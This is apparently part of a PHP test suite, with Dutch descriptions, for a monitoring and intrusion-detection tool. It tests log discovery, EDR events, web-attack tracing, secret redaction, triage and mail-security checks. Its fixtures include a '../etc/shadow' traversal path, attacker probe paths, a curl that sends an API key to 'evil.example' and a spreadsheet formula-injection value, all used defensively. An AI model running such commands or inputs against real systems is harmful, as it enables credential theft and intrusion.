LogWatch::setEnabled($lwId, false);
$lwFeed(20, 'ci-lw6');
ok(count($lwAlerts()) === 2, 'uitgezet: telt niet meer en meldt niets');
LogWatch::delete($lwId);
LogWatch::delete($lwNone);
ok(!q('SELECT 1 FROM log_watch_state WHERE watch_id IN (?, ?)', [$lwId, $lwNone])->fetchColumn() && !q('SELECT 1 FROM log_watches')->fetchColumn(), 'verwijderd, met de stand en de tellingen');

section('Logs vinden op de server (1.213.0)');
q('UPDATE hosts SET logscan_req = 0 WHERE id = ?', [$ha]);
ok(!in_array("0\tlogscan\t0", LogStore::agentLines($ha), true), 'zonder verzoek geen regel logscan naar de agent');
q('UPDATE hosts SET logscan_req = 2 WHERE id = ?', [$ha]);
ok(in_array("0\tlogscan\t2", LogStore::agentLines($ha), true), 'Opnieuw zoeken: de agent krijgt de regel logscan met de teller');
$lfT = time();
$lfScan = ['at' => $lfT, 'req' => 1, 'dirs' => '/var/log', 'files' => [['/var/log/auth.log', 100, $lfT], ['/var/log/nginx/access.log', 200, $lfT], ['/var/log/nginx/error.log', 50, $lfT],
    ['/var/log/apt/history.log', 10, $lfT], ['/var/log/old.log', 5, $lfT - 90 * 86400], ['/var/log/../etc/shadow', 1, $lfT]],
    'docker' => [['vaultwarden', 'vaultwarden/server', 'running', 'docker'], ['bad name!', 'x', 'running', 'docker']], 'units' => [['ssh.service', 40], ['cron.service', 900]], 'ha' => [], 'noread' => ['/var/log/private']];
LogStore::storeScan($ha, $lfScan);
$lf = LogStore::found($ha);
$lfNames = array_column($lf['groups']['dirs'], 'name');
$lfNginx = $lf['groups']['dirs'][array_search('nginx', $lfNames, true)] ?? null;
ok($lfNginx && $lfNginx['folder'] && $lfNginx['spec'] === '/var/log/nginx/*.log' && count($lfNginx['files']) === 2 && $lfNginx['rec'], 'een map met meer bestanden wordt één bron (map/*.log), aanbevolen');
ok(in_array('history.log', $lfNames, true) && !in_array('shadow', $lfNames, true) && end($lf['groups']['dirs'])['name'] === 'old.log' && end($lf['groups']['dirs'])['quiet'],
    'één bestand in een submap los; paden met .. weggelaten; stil (90 dagen) onderaan');
ok(count($lf['groups']['docker']) === 1 && $lf['groups']['docker'][0]['rec'] && $lf['groups']['units'][0]['name'] === 'ssh.service' && end($lf['groups']['units'])['kind'] === 'journal',
    'containers (ongeldige naam weg), services met de aanbevolen bovenaan en de hele journal onderaan');
ok($lf['pending'] && $lf['new'] === 0 && $lf['noread'] === ['/var/log/private'], 'nog een verzoek open (teller 2, lijst van verzoek 1); de eerste keer niets "nieuw"; geen leesrechten genoemd');
LogStore::save($ha, ['kind' => 'file', 'spec' => '/var/log/nginx/*', 'name' => 'nginx']);
$lfScan['files'][] = ['/var/log/fail2ban.log', 9, $lfT];
$lfScan['req'] = 2;
LogStore::storeScan($ha, $lfScan);
q("UPDATE agent_data SET updated_at = NOW() - INTERVAL 1 MINUTE WHERE host_id = ? AND metric = 'logscan'", [$ha]);
Paths::cleanAgentData($ha, now());
$lf = LogStore::found($ha);
$lfBy = array_column($lf['groups']['dirs'], null, 'name');
ok(!$lf['pending'] && $lf['new'] === 1 && $lfBy['fail2ban.log']['new'] && $lfBy['nginx']['have'] && !$lfBy['auth.log']['have'],
    'opnieuw gezocht: fail2ban.log is nieuw, nginx is al verzameld (met een eigen patroon), en de lijst blijft na het opruimen van een rapport');

// 1.219.0: de RzSense-kern (oordeel) en IDS Live (samenvatting, incident bij een treffer, proces stoppen alleen als het mag)
$sv = SelfStatus::verdict(['disk' => ['pct' => 82.0, 'full_days' => 140], 'mem' => ['pct' => 40.0], 'cpu' => ['pct' => 10.0, 'load' => [0.2, 0.3, 0.2], 'cores' => 4],
    'cron' => ['ago' => 30, 'over' => 0], 'errors' => ['n' => 0, 'fatal' => 0]]);
$sv2 = SelfStatus::verdict(['disk' => ['pct' => 50.0, 'full_days' => null], 'mem' => ['pct' => 40.0], 'cpu' => null, 'cron' => ['ago' => 900, 'over' => 0], 'errors' => ['n' => 2, 'fatal' => 1]]);
$sv3 = SelfStatus::verdict(['disk' => ['pct' => 40.0, 'full_days' => null], 'mem' => ['pct' => 30.0], 'cpu' => null, 'cron' => ['ago' => 20, 'over' => 0], 'errors' => ['n' => 0, 'fatal' => 0]]);
ok($sv[0] === 1 && count($sv[1]) === 1 && $sv2[0] === 2 && count($sv2[1]) === 2 && $sv3[0] === 0 && !$sv3[1],
    'RzSense-kern: disk 82% = aandacht; cron stil en een ernstige fout = probleem; anders gezond');
$ss = SelfStatus::get();
ok(isset($ss['status'], $ss['db']['size'], $ss['cron']) && in_array($ss['src'], ['self', 'agent'], true), 'RzSense-kern: self_status geeft oordeel, database en cron');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-live', '10.0.0.90', 'agent')");
$hl = (int) db()->lastInsertId();
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, status, created_at, last_seen) VALUES (?, 2, 'edr', 'rz-dlexec|/usr/bin/bash<sshd', 'x', 'x', 'open', NOW(), NOW())", [$hl]);
$il = (int) db()->lastInsertId();
q("INSERT INTO edr_events (host_id, at, kind, sig, data, rule, sev, own) VALUES (?, NOW(), 'x', 'a', ?, 'rz-dlexec', 2, NULL)", [$hl, json_encode(['exe' => '/usr/bin/bash', 'pid' => 4242, 'st' => 777])]);
$el = (int) db()->lastInsertId();
q("INSERT INTO edr_events (host_id, at, kind, sig, data, rule, sev, own) VALUES (?, NOW(), 'x', 'b', ?, NULL, 0, 'agent')", [$hl, json_encode(['exe' => '/usr/sbin/smartctl', 'pid' => 4243, 'st' => 778])]);
$eo = (int) db()->lastInsertId();
$lsum = Edr::liveSummary($hl);
$lfeed = Edr::feed(50, $hl);
$lown = Edr::feed(50, $hl, false, 0, true, true);
ok($lsum['day']['n'] === 2 && $lsum['day']['hits'] === 1 && $lsum['day']['crit'] === 1 && $lsum['day']['own'] === 1 && $lsum['kinds']['exec']['hits'] === 1 && $lsum['hours'][23]['sev'] === 2 && $lsum['list']['hits'] === 1,
    'Live: samenvatting 24 uur (treffer, critical, toegestaan, per soort en het laatste uur)');
$lhit = array_values(array_filter($lfeed, fn($x) => $x['id'] === $el))[0] ?? null;
ok($lhit && $lhit['inc'] === $il && $lhit['rule_what'] && count($lown) === 1 && $lown[0]['id'] === $eo, 'Live: treffer met incident en uitleg; Toegestaan toont alleen wat van RzSense zelf is');
ok(Edr::killFromEvent($el, 'ci') === true && (bool) q('SELECT 1 FROM ids_kills WHERE host_id = ? AND pid = 4242 AND start = 777', [$hl])->fetchColumn()
    && Edr::killFromEvent($eo, 'ci') !== true, 'Live: proces stoppen alleen met pid en starttijd van de agent, nooit iets van RzSense zelf');
q('DELETE FROM ids_kills WHERE host_id = ?', [$hl]);
q('DELETE FROM edr_events WHERE host_id = ?', [$hl]);
q('DELETE FROM ids_incidents WHERE host_id = ?', [$hl]);
q('DELETE FROM hosts WHERE id = ?', [$hl]);

// 1.220.0: memo() bewaart kort; mDS geeft per server de ping (laatste metingen, gemiddeld, verlies)
$mk = 'ci-memo-' . bin2hex(random_bytes(4));
$m1 = memo($mk, 60, static fn() => ['a' => 1]);
$m2 = memo($mk, 60, static fn() => ['a' => 2]);
ok($m1 === ['a' => 1] && $m2 === ['a' => 1], 'memo: binnen de tijd het bewaarde antwoord');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-mds', '10.0.0.91', 'remote')");
$hm = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, status, enabled) VALUES (?, 'ping', 'Ping', 0, 1)", [$hm]);
$cm = (int) db()->lastInsertId();
q('INSERT INTO results (check_id, status, value, created_at) VALUES (?, 0, 2.0, NOW() - INTERVAL 30 MINUTE), (?, 0, 4.0, NOW() - INTERVAL 20 MINUTE), (?, 2, NULL, NOW() - INTERVAL 10 MINUTE)', [$cm, $cm, $cm]);
$mp = Mds::data()['hosts'][$hm]['ping'] ?? null;
ok($mp && $mp['last'] === [2.0, 4.0, null] && $mp['avg'] == 3.0 && $mp['max'] == 4.0 && abs($mp['loss'] - 33.3) < 0.1, 'mDS: ping per apparaat (laatste, gemiddeld, hoogste, verlies)');
q('DELETE FROM results WHERE check_id = ?', [$cm]);
q('DELETE FROM checks WHERE host_id = ?', [$hm]);
q('DELETE FROM hosts WHERE id = ?', [$hm]);

// 1.221.1: een deadlock (1213) of lock-timeout (1205) mag opnieuw; een ontbrekende kolom niet
$dl = new PDOException('Deadlock found');
$dl->errorInfo = ['40001', 1213, 'Deadlock found when trying to get lock'];
$nc = new PDOException('Unknown column');
$nc->errorInfo = ['42S22', 1054, 'Unknown column'];
ok(db_retryable($dl) && !db_retryable($nc) && !db_retryable(new RuntimeException('x')), 'deadlock en lock-timeout: opnieuw proberen; andere fouten niet');
ok(Installer::ensureSchema() === null, 'database bijwerken: al bij, met de lock niets te doen');

// 1.222.0: het hele pad van een webaanval (reverse proxy → site → dienst; agent 1.86.0)
save_setting('ids_enabled', '1');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-proxy', '10.0.0.95', 'agent'), ('ci-vault', '10.0.0.96', 'agent')");
$hp = (int) db()->lastInsertId();   // bij meer rijen tegelijk: het id van de eerste
$hpx = q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch();
WebLog::process($hpx, ['swag' => ['path' => '/opt/swag/config/log/nginx/rzsense.log', 'kind' => 'swag', 'ctr' => 'swag', 'full' => 1, 'ips' => [
    '198.51.100.7' => [14, 12, 2, 0, 'sqlmap', ['/.env', '/admin'], [['vault.ci.example', '172.18.0.7:80', 'vaultwarden', 14, 0], ['ha.ci.example', '10.0.0.96:8123', '', 3, 1]]],
    '198.51.100.8' => [9, 0, 0, 9, 'zgrab', ['/'], [['_', '-', '', 9, 0]]],
]]]);
$st = q("SELECT kind, ctr, full FROM weblog_state WHERE host_id = ? AND src = 'swag'", [$hp])->fetch();
$inc = q("SELECT i.*, h.name AS host_name FROM ids_incidents i JOIN hosts h ON h.id = i.host_id WHERE i.host_id = ? AND i.dkey = 'swag|198.51.100.7'", [$hp])->fetch();
$wp = $inc ? WebLog::path($inc) : null;
ok($st && $st['kind'] === 'swag' && $st['ctr'] === 'swag' && (int) $st['full'] === 1, 'webaanval: soort proxy, container en "met site" bewaard');
ok($wp && $wp['proxy']['label'] === 'SWAG' && $wp['sites'][0]['site'] === 'vault.ci.example' && $wp['sites'][0]['svc'] === 'vaultwarden'
    && $wp['sites'][1]['svc'] === 'ci-vault' && $wp['verdict']['lvl'] === 'warn' && $wp['ua'] === 'sqlmap',
    'webaanval: pad (SWAG → site → container of eigen server) met een waarschuwing bij een gewoon antwoord');
$ws = WebLog::sites(24)['sites'];
$bySite = array_column($ws, null, 'site');
ok(isset($bySite['vault.ci.example'], $bySite['']) && $bySite['vault.ci.example']['n'] === 14 && $bySite['vault.ci.example']['ips'] === 1 && $bySite['']['n'] === 9
    && $ws[count($ws) - 1]['site'] === '', 'aanvallen per site: per site geteld, scans op je IP-adres apart en onderaan');
$i2 = q("SELECT i.*, h.name AS host_name FROM ids_incidents i JOIN hosts h ON h.id = i.host_id WHERE i.host_id = ? AND i.dkey = 'swag|198.51.100.8'", [$hp])->fetch();
$w2 = $i2 ? WebLog::path($i2) : null;
ok($w2 === null || ($w2['verdict']['lvl'] ?? '') === 'ok', 'webaanval: proxy weigerde zelf (444) = niet gelukt');
WebLog::process($hpx, ['swag' => ['path' => '/var/log/nginx/access.log', 'ips' => ['198.51.100.9' => [3, 3, 0, 0, '', ['/.git/config']]]]]);
$i3 = q("SELECT i.*, h.name AS host_name FROM ids_incidents i JOIN hosts h ON h.id = i.host_id WHERE i.host_id = ? AND i.dkey = 'swag|198.51.100.9'", [$hp])->fetch();
$w3 = $i3 ? WebLog::path($i3) : null;
ok($w3 && $w3['sites'] === [] && $w3['verdict'] === null, 'webaanval: oude agent of log zonder site: alleen aanvaller → proxy, zonder oordeel');
// 1.222.1: tokens in adressen weggelakt, ook in wat al bewaard was
WebLog::process($hpx, ['swag' => ['path' => '/x', 'ips' => ['198.51.100.10' => [2, 2, 0, 0, '', ['/.env?token=GEHEIM1&a=1', '/reset?password=GEHEIM2']]]]]);
$d4 = (string) q("SELECT CONCAT(title, ' ', detail) FROM ids_incidents WHERE host_id = ? AND dkey = 'swag|198.51.100.10'", [$hp])->fetchColumn();
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip) VALUES (?, 1, 'web_attack', 'swag|198.51.100.11', 'Web: aanvalspad /.env?api_key=GEHEIM3 vanaf 198.51.100.11', 'Paden: /a?refresh_token=GEHEIM4', '198.51.100.11')", [$hp]);
$old = (int) db()->lastInsertId();
Installer::runSchema();
$d5 = (string) q("SELECT CONCAT(title, ' ', detail) FROM ids_incidents WHERE id = ?", [$old])->fetchColumn();
ok($d4 !== '' && !str_contains($d4, 'GEHEIM') && str_contains($d4, 'token=***') && !str_contains($d5, 'GEHEIM') && str_contains($d5, 'api_key=***') && str_contains($d5, 'refresh_token=***'),
    'webaanval: tokens en wachtwoorden in adressen weggelakt (nieuw, en bestaande na een update)');
q('DELETE FROM hosts WHERE id IN (?, ?)', [$hp, $hp + 1]);

// 1.222.2: geheimen in commando's weglakken; de curl van de agent zelf is geen incident
ok(Inspect::redactCmd('curl -H "X-Agent-Token: GEHEIM1" -H X-Api-Key: GEHEIM2 -u bob:GEHEIM3 --password=GEHEIM4 -H "Authorization: Bearer GEHEIM5" https://x/?token=GEHEIM6')
    === 'curl -H "X-Agent-Token: ***" -H X-Api-Key: *** -u bob:*** --password=*** -H "Authorization: Bearer ***" https://x/?token=***', 'commando: headers, -u, --password en tokens weggelakt');
save_setting('ids_enabled', '1');
q("INSERT INTO hosts (name, address, mode, agent_key_id, edr_on) VALUES ('ci-pve', '10.0.0.97', 'agent', 'abcdef0123456789', 1)");
$hpv = (int) db()->lastInsertId();
$hpvx = q('SELECT * FROM hosts WHERE id = ?', [$hpv])->fetch();
$cur = static fn(string $kid) => ['k' => 'x', 't' => time(), 'pid' => 7001, 'st' => 1, 'uid' => 0, 'u' => 'root', 'exe' => '/usr/bin/curl', 'comm' => 'curl', 'pc' => 'bash',
    'argv' => ['curl', '-fsS', '-X', 'POST', '-H', "X-Agent-Key: $kid", '--data-binary', '@/var/lib/rzmon/r.json', 'https://rz.example/api.php?action=agent'],
    'cmd' => "curl -fsS -X POST -H X-Agent-Key: $kid --data-binary @/var/lib/rzmon/r.json https://rz.example/api.php?action=agent"];
ok(Edr::isAgentCurl($hpvx, $cur('abcdef0123456789')['cmd']) && !Edr::isAgentCurl($hpvx, $cur('ffffffffffffffff')['cmd']), 'agent-curl: alleen met het kenmerk van de eigen sleutel van deze server');
Edr::process($hpvx, ['ev' => [$cur('abcdef0123456789'), ['k' => 'x', 't' => time(), 'pid' => 7002, 'st' => 1, 'uid' => 0, 'u' => 'root', 'exe' => '/usr/bin/curl', 'comm' => 'curl', 'pc' => 'bash',
    'argv' => ['curl', '-H', 'X-Api-Key: GEHEIM7', 'https://evil.example/'], 'cmd' => 'curl -H X-Api-Key: GEHEIM7 https://evil.example/']]]);
$own = (int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND detail LIKE '%X-Agent-Key%'", [$hpv])->fetchColumn();
$leak = (int) q("SELECT COUNT(*) FROM edr_events WHERE host_id = ? AND (data LIKE '%GEHEIM7%' OR data LIKE '%abcdef0123456789%')", [$hpv])->fetchColumn()
    + (int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND CONCAT(title, detail) LIKE '%GEHEIM7%'", [$hpv])->fetchColumn();
ok($own === 0 && $leak === 0, 'endpoint-bewaking: de eigen curl van de agent geeft geen incident, en geheimen worden niet bewaard');
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip) VALUES (?, 1, 'edr', 'sigma|x', 'Sigma: Suspicious Curl', 'curl -fsS -H X-Agent-Key: abcdef0123456789 --data-binary @/var/lib/rzmon/r.json', NULL)", [$hpv]);
$oi = (int) db()->lastInsertId();
Installer::runSchema();
$o = q('SELECT status, detail FROM ids_incidents WHERE id = ?', [$oi])->fetch();
ok($o['status'] === 'done' && !str_contains($o['detail'], 'abcdef0123456789'), 'update: oud incident over de eigen curl afgehandeld en het kenmerk weggelakt');
q('DELETE FROM hosts WHERE id = ?', [$hpv]);

// 1.223.0: slimme oordelen: per soort, regels eerst, jouw keuze telt en geldt voortaan
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-tri', '10.0.0.98', 'agent')");
$ht = (int) db()->lastInsertId();
$mk = static function (string $type, string $dkey, string $title, ?string $ip, int $sev = 1) use ($ht): array {
    q('INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip) VALUES (?, ?, ?, ?, ?, ?, ?)', [$ht, $sev, $type, $dkey, $title, '', $ip]);
    return q('SELECT * FROM ids_incidents WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
};
$a1 = $mk('edr', 'sigma-curl|x', 'Sigma: Suspicious Curl · curl pid 1234', null);
$a2 = $mk('edr', 'sigma-curl|y', 'Sigma: Suspicious Curl · curl pid 98765', null);
$d1 = $mk('decoy_user', '203.0.113.7', 'Inlogpoging met honeypot-gebruiker admin vanaf 203.0.113.7', '203.0.113.7');
ok(Triage::fp($a1) === Triage::fp($a2) && Triage::fp($a1) !== Triage::fp($d1), 'oordeel: dezelfde soort heeft dezelfde vingerafdruk (pid, IP en getallen tellen niet mee)');
ok((Triage::rule($d1)[0] ?? '') === 'real' && Triage::rule($a1) === null, 'oordeel: honeypot = echt via een regel (zonder AI); onbekende soort niet');
Triage::fromAi((int) $a1['id'], 'benign', 'Een gewone download.');
$r2 = q('SELECT tri_v, tri_src FROM ids_incidents WHERE id = ?', [$a2['id']])->fetch();
ok($r2['tri_v'] === 'benign' && $r2['tri_src'] === 'h' && (Triage::known(Triage::fp($a1))[0] ?? '') === 'benign', 'oordeel: één AI-antwoord geldt ook voor de andere incidenten van die soort, en wordt onthouden');
Triage::fromUser($a1, 'real', 'admin');
$k = Triage::known(Triage::fp($a1));
Triage::fromAi((int) $a2['id'], 'benign', 'AI zegt iets anders');
$k2 = Triage::known(Triage::fp($a1));
ok(($k[0] ?? '') === 'real' && ($k[2] ?? '') === 'u' && ($k2[0] ?? '') === 'real' && ($k2[2] ?? '') === 'u'
    && q('SELECT tri_src FROM ids_incidents WHERE id = ?', [$a2['id']])->fetchColumn() === 'u', 'oordeel: jouw keuze wint en blijft staan, ook als de AI later iets anders zegt');
ok((Triage::map()[(int) $a1['id']][2] ?? '') === 'u', 'oordeel: in de lijst met de bron (jij)');
q('DELETE FROM ids_triage WHERE fp IN (?, ?)', [Triage::fp($a1), Triage::fp($d1)]);
q('DELETE FROM hosts WHERE id = ?', [$ht]);

// 1.224.0: Trends: robuuste lijn, alleen een trend als het consequent beweegt, en wanneer een grens geraakt wordt
$f = Trends::fit([0 => 1.0, 1 => 2.0, 2 => 3.0, 3 => 100.0, 4 => 5.0]);
ok(abs($f[0] - 1.0) < 1e-9 && abs($f[1] - 1.0) < 1e-9, 'trends: Theil-Sen trekt zich niets aan van één uitschieter');
$mk = static function (callable $fn): array {
    $o = [];
    for ($i = 59; $i >= 0; $i--) {
        $o[date('Y-m-d', strtotime("-$i day"))] = $fn(59 - $i);
    }
    return $o;
};
$base = ['id' => 'x', 'grp' => 'cap', 'icon' => '💽', 'title' => 'Disk', 'unit' => '%', 'eff' => [null, 1], 'limit' => 95.0];
$up = Trends::judge($mk(fn($x) => 70 + $x * 0.1 + (($x % 7) === 0 ? 3 : 0)), $base);
ok($up && $up['sig'] && $up['bad'] && $up['eta_days'] !== null && $up['eta_days'] > 100 && $up['eta_days'] < 260, 'trends: disk die gestaag voller wordt geeft een trend en een datum waarop hij vol is');
$flat = Trends::judge($mk(fn($x) => 70 + (($x * 7) % 5) - 2), $base);
ok($flat && !$flat['sig'] && $flat['eta'] === null, 'trends: alleen ruis is stabiel (geen trend, geen datum)');
$tiny = Trends::judge($mk(fn($x) => 70 + $x * 0.01), $base);
ok($tiny && !$tiny['sig'], 'trends: een heel kleine verandering (0,3 punt per maand) telt niet');
$down = Trends::judge($mk(fn($x) => 23 - $x * 0.06), ['hb' => false, 'eff' => [5, 0.5], 'limit' => 10.0, 'unit' => ' min'] + $base);
ok($down && $down['bad'] && $down['eta'] !== null, 'trends: dalende UPS-looptijd (lager is slechter) met een vervangdatum');
ok(Trends::judge(array_slice($mk(fn($x) => $x), -10, null, true), $base) === null, 'trends: te weinig dagen = geen oordeel');

// 1.224.3: IDS-opruiming laat open incidenten staan; opruimen in stukjes
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-purge', '10.0.0.97', 'agent')");
$hp = (int) db()->lastInsertId();
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, status, created_at, last_seen) VALUES
   (?, 1, 'x', 'p1', 'oud open', '', 'open', NOW() - INTERVAL 400 DAY, NOW() - INTERVAL 400 DAY),
   (?, 1, 'x', 'p2', 'oud klaar', '', 'done', NOW() - INTERVAL 400 DAY, NOW() - INTERVAL 400 DAY)", [$hp, $hp]);
Ids::purge();
$left = q("SELECT title FROM ids_incidents WHERE host_id = ? ORDER BY title", [$hp])->fetchAll(PDO::FETCH_COLUMN);
ok(in_array('oud open', $left, true) && !in_array('oud klaar', $left, true), 'opruimen: een oud maar open IDS-incident blijft, een afgehandeld gaat weg');
q('DELETE FROM hosts WHERE id = ?', [$hp]);
q("CREATE TEMPORARY TABLE ci_del (id INT AUTO_INCREMENT PRIMARY KEY, v INT)");
for ($i = 0; $i < 45; $i++) {
    q('INSERT INTO ci_del (v) VALUES ' . implode(',', array_fill(0, 1000, '(1)')));
}
ok(Retention::deleteBatched('DELETE FROM ci_del WHERE v > ?', [0]) === 45000 && !q('SELECT COUNT(*) FROM ci_del')->fetchColumn(), 'opruimen in stukjes: alles weg, in meerdere rondes');

section('Logboek per server (1.226.0)');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-log', '10.0.0.96', 'agent')");
$hl = (int) db()->lastInsertId();
$hostRow = q('SELECT * FROM hosts WHERE id = ?', [$hl])->fetch();
$ev = ['act' => [
    ['id' => '1700000000-1-1-1', 't' => time() - 60, 'm' => 'firewall', 'ok' => 1, 'a' => 'Firewall bijgewerkt', 'd' => "3 geblokkeerde IP's"],
    ['id' => '1700000000-1-2-2', 't' => time() - 30, 'm' => 'onzin', 'ok' => 0, 'a' => "EDR\x01 mislukt", 'd' => ''],
    ['id' => 'x', 't' => time(), 'm' => 'edr', 'ok' => 1, 'a' => 'ongeldig kenmerk', 'd' => ''],
]];
ActionLog::fromAgent($hostRow, $ev);
ActionLog::fromAgent($hostRow, $ev);   // opnieuw verstuurd (store-and-forward): niet dubbel
$rows = q('SELECT module, action, ok FROM host_actions WHERE host_id = ? ORDER BY id', [$hl])->fetchAll();
ok(count($rows) === 2, 'logboek: regels van de agent één keer opgeslagen, ook als hij ze opnieuw stuurt; een ongeldig kenmerk telt niet');
ok($rows[1]['module'] === 'agent' && $rows[1]['action'] === 'EDR mislukt' && (int) $rows[1]['ok'] === 0, 'logboek: onbekend onderdeel wordt "agent", stuurtekens eruit, mislukt blijft mislukt');
ChangeLog::record('host', $hl, 'update', 'ci-log (⏱)', ['agent_tick' => null, 'name' => 'ci-log'], ['agent_tick' => 120, 'name' => 'ci-log']);
ChangeLog::record('host', $hl, 'update', 'ci-log (🔗)', ['agent_token' => 'geheim1'], ['agent_token' => 'geheim2']);
$list = ActionLog::list(['host_id' => $hl, 'days' => 1]);
$chg = array_values(array_filter($list, static fn($r) => $r['kind'] === 'change'));
ok(count($list) === 4 && count($chg) === 2 && str_contains($chg[1]['detail'] . $chg[0]['detail'], 'agent_tick: – → 120'), 'logboek: acties en wijzigingen van de server samen in één lijst');
ok(!str_contains(json_encode($list), 'geheim'), 'logboek: tokens staan nooit in de lijst');
ok(count(ActionLog::list(['host_id' => $hl, 'days' => 1, 'ok' => '0'])) === 1 && count(ActionLog::list(['host_id' => $hl, 'days' => 1, 'module' => 'firewall'])) === 1, 'logboek: filter op mislukt en op onderdeel');
ok(count(ActionLog::list(['host_id' => $hl, 'days' => 1, 'source' => 'agent'])) === 2, 'logboek: filter op bron (alleen de agent)');
$csv = ActionLog::csv([['at' => now(), 'host' => 'x', 'source' => 'user', 'module' => 'agent', 'action' => '=HYPERLINK("x")', 'detail' => '', 'ok' => true, 'username' => 'a', 'ip' => '']]);
ok(str_contains($csv, "'=HYPERLINK"), 'logboek: CSV zonder Excel-formules');
q("UPDATE host_actions SET at = NOW() - INTERVAL 400 DAY WHERE host_id = ? AND module = 'firewall'", [$hl]);
ActionLog::purge();
ok((int) q('SELECT COUNT(*) FROM host_actions WHERE host_id = ?', [$hl])->fetchColumn() === 1, 'logboek: opruimen na de bewaartermijn (standaard 365 dagen)');
q('DELETE FROM hosts WHERE id = ?', [$hl]);

section('E-mailbeveiliging en end-of-life (1.227.0)');
$kp = openssl_pkey_new(['private_key_bits' => 2048, 'private_key_type' => OPENSSL_KEYTYPE_RSA]);
$key2048 = preg_replace('/-----[A-Z ]+-----|\s+/', '', (string) openssl_pkey_get_details($kp)['key']);
$good = ['mx' => [[10, 'mx.example.nl']], 'spf' => ['v=spf1 include:_spf.example.net -all'], 'spf_lookups' => 3,
    'dmarc' => ['v=DMARC1; p=reject; rua=mailto:d@example.nl'], 'dkim' => ['google' => "v=DKIM1; k=rsa; p=$key2048"],
    'sts' => ['v=STSv1; id=1'], 'sts_policy' => ['mode' => 'enforce', 'mx' => ['mx.example.nl']], 'tlsrpt' => ['v=TLSRPTv1; rua=mailto:t@example.nl']];
$r = MailSec::evaluate('example.nl', $good);
ok($r['worst'] === 'ok' && $r['score'] >= 95, 'e-mail: SPF -all, DMARC reject, DKIM 2048, MTA-STS enforce = in orde');
$r = MailSec::evaluate('example.nl', ['dkim' => ['2015' => 'bits=2048']] + $good);
ok(array_column($r['items'], 'st', 'key')['dkim'] === 'ok', 'e-mail: DKIM als alleen de lengte onthouden is (bits=2048) = in orde (1.247.3)');
$r = MailSec::evaluate('example.nl', ['dkim' => ['old' => 'bits=1024']] + $good);
ok(array_column($r['items'], 'st', 'key')['dkim'] === 'warn', 'e-mail: DKIM bits=1024 = warning (1.247.3)');
$big = json_encode(['dkim' => ['2015'], 'starttls' => true, '_mail' => ['spf' => [str_repeat('x', 900)]]]);
q("INSERT INTO hosts (name, address, mode) VALUES ('mailsec-lang', '127.0.0.1', 'remote')");
$hm = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, name, type, target, metric, options) VALUES (?, 'mail', 'domain', 'example.nl', 'mail', ?)", [$hm, $big]);
ok(strlen((string) q('SELECT options FROM checks WHERE host_id = ?', [$hm])->fetchColumn()) === strlen($big), 'checks.options past meer dan 500 tekens (1.247.3)');
q('DELETE FROM checks WHERE host_id = ?', [$hm]);
q('DELETE FROM hosts WHERE id = ?', [$hm]);
$r = MailSec::evaluate('example.nl', ['mx' => [[10, 'mx.example.nl']], 'spf' => [], 'dmarc' => [], 'dkim' => []]);
$keys = array_column(array_filter($r['items'], static fn($i) => $i['st'] === 'crit'), 'key');
ok($r['worst'] === 'crit' && in_array('spf', $keys, true) && in_array('dmarc', $keys, true), 'e-mail: geen SPF en geen DMARC = critical');
ok(str_contains(json_encode($r['items']), 'v=spf1 mx -all'), 'e-mail: met een SPF-record om te plakken');
$r = MailSec::evaluate('example.nl', ['dmarc' => ['v=DMARC1; p=none'], 'spf' => ['v=spf1 +all']] + $good);
$st = array_column($r['items'], 'st', 'key');
ok($st['spf'] === 'crit' && $st['dmarc'] === 'warn', 'e-mail: +all = critical, DMARC p=none = warning');
$r = MailSec::evaluate('example.nl', ['spf_lookups' => 12] + $good);
ok(array_column($r['items'], 'st', 'key')['spf_n'] === 'crit', 'e-mail: meer dan 10 DNS-opzoekingen in SPF = critical');
$r = MailSec::evaluate('parked.nl', ['mx' => [], 'spf' => ['v=spf1 -all'], 'dmarc' => ['v=DMARC1; p=reject']]);
ok($r['worst'] === 'ok' && !$r['sends'], 'e-mail: domein zonder mail met -all en reject = in orde, geen DKIM nodig');
$r = MailSec::evaluate('parked.nl', ['mx' => [], 'spf' => ['v=spf1 include:x.nl ~all'], 'dmarc' => ['v=DMARC1; p=quarantine']]);
ok(array_column($r['items'], 'st', 'key')['spf'] === 'warn' && array_column($r['items'], 'st', 'key')['dmarc'] === 'warn', 'e-mail: domein zonder mail zonder -all/reject = warning met advies');
ok(MailSec::keyBits("v=DKIM1; p=$key2048") === 2048 && MailSec::keyBits('v=DKIM1; p=') === 0, 'e-mail: DKIM-sleutellengte (2048, ingetrokken)');

$inv = ['os_id' => 'debian', 'os_version' => '11', 'os_name' => 'Debian GNU/Linux 11', 'packages' => json_encode([
    ['php8.2-cli', '8.2.7-1~deb12u1', 'amd64', 'php8.2', ''], ['mariadb-server', '1:10.11.6-0+deb12u1', 'amd64', '', ''],
    ['docker-ce', '5:24.0.7-1~debian.11~bullseye', 'amd64', '', ''], ['nginx', '1.22.1-9', 'amd64', '', ''], ['bash', '5.2', 'amd64', '', '']])];
$det = array_column(Eol::detect($inv), null, 'product');
ok(($det['debian']['cycle'] ?? '') === '11' && ($det['php']['cycle'] ?? '') === '8.2' && ($det['mariadb']['cycle'] ?? '') === '10.11'
    && ($det['docker-engine']['cycle'] ?? '') === '24' && ($det['nginx']['cycle'] ?? '') === '1.22' && count($det) === 5, 'end-of-life: besturingssysteem en software herkend (epoch en achtervoegsel weg)');
$now = strtotime('2026-11-10');
$deb = [['cycle' => '13', 'eol' => '2030-06-10', 'latest' => '13.1'], ['cycle' => '12', 'eol' => '2028-06-10', 'latest' => '12.8'], ['cycle' => '11', 'eol' => '2024-08-14', 'latest' => '11.11']];
